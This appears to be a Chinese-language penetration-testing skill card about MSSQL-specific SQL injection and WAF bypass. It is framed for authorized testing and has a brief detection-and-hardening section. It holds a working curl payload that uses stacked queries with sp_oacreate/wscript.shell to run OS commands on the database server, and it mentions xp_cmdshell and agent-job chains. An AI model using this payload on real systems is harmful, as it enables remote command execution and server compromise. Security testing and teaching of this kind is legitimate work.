---
title: "SQL 注入：MSSQL 特有面"
severity: high
product: ""
versions: ""
ports: ""
keywords: "sql,注入,mssql,特有面,next-gen,appsec,sqli-mssql-bypass,md,特有面｜web应用安全·绕过阶段｜sql,——,过滤,waf,绕过"
entry: "- 绕过后行为与直接利用一致，记录 WAF 拦截特征"
verified: false
sources: "HACKSEEK · next-gen/appsec/sqli-mssql-bypass.md"
---

# SQL 注入：MSSQL 特有面

> 域：Web应用安全 · 阶段：绕过 · 难度：高阶
> 定位：SQL 注入：MSSQL 特有面 —— 过滤/WAF 绕过

## 目标与场景
MSSQL 的 xp_cmdshell/OLE Automation/堆叠查询是注入到系统命令的直通车。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
# xp_cmdshell 被禁：sp_oacreate COM 执行
curl -s "http://target/item?id=1'; DECLARE @o INT; EXEC sp_oacreate 'wscript.shell',@o OUT; EXEC sp_oamethod @o,'run',NULL,'cmd /c whoami >c:\\out.txt'--"
# 代理作业/sp_readerrorlog 备选链
```

## 验证方法
- 绕过后行为与直接利用一致，记录 WAF 拦截特征

## 常见失败与修正
- 编码/引号问题：Windows 命令注意单引号路径与 -gt/-eq 比较
- 网络受限：先探测出网与 DNS，再判断是否需要代理

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：sqli-mssql
- 用 skill_search 检索：bypass
- 用 skill_search 检索：WAF
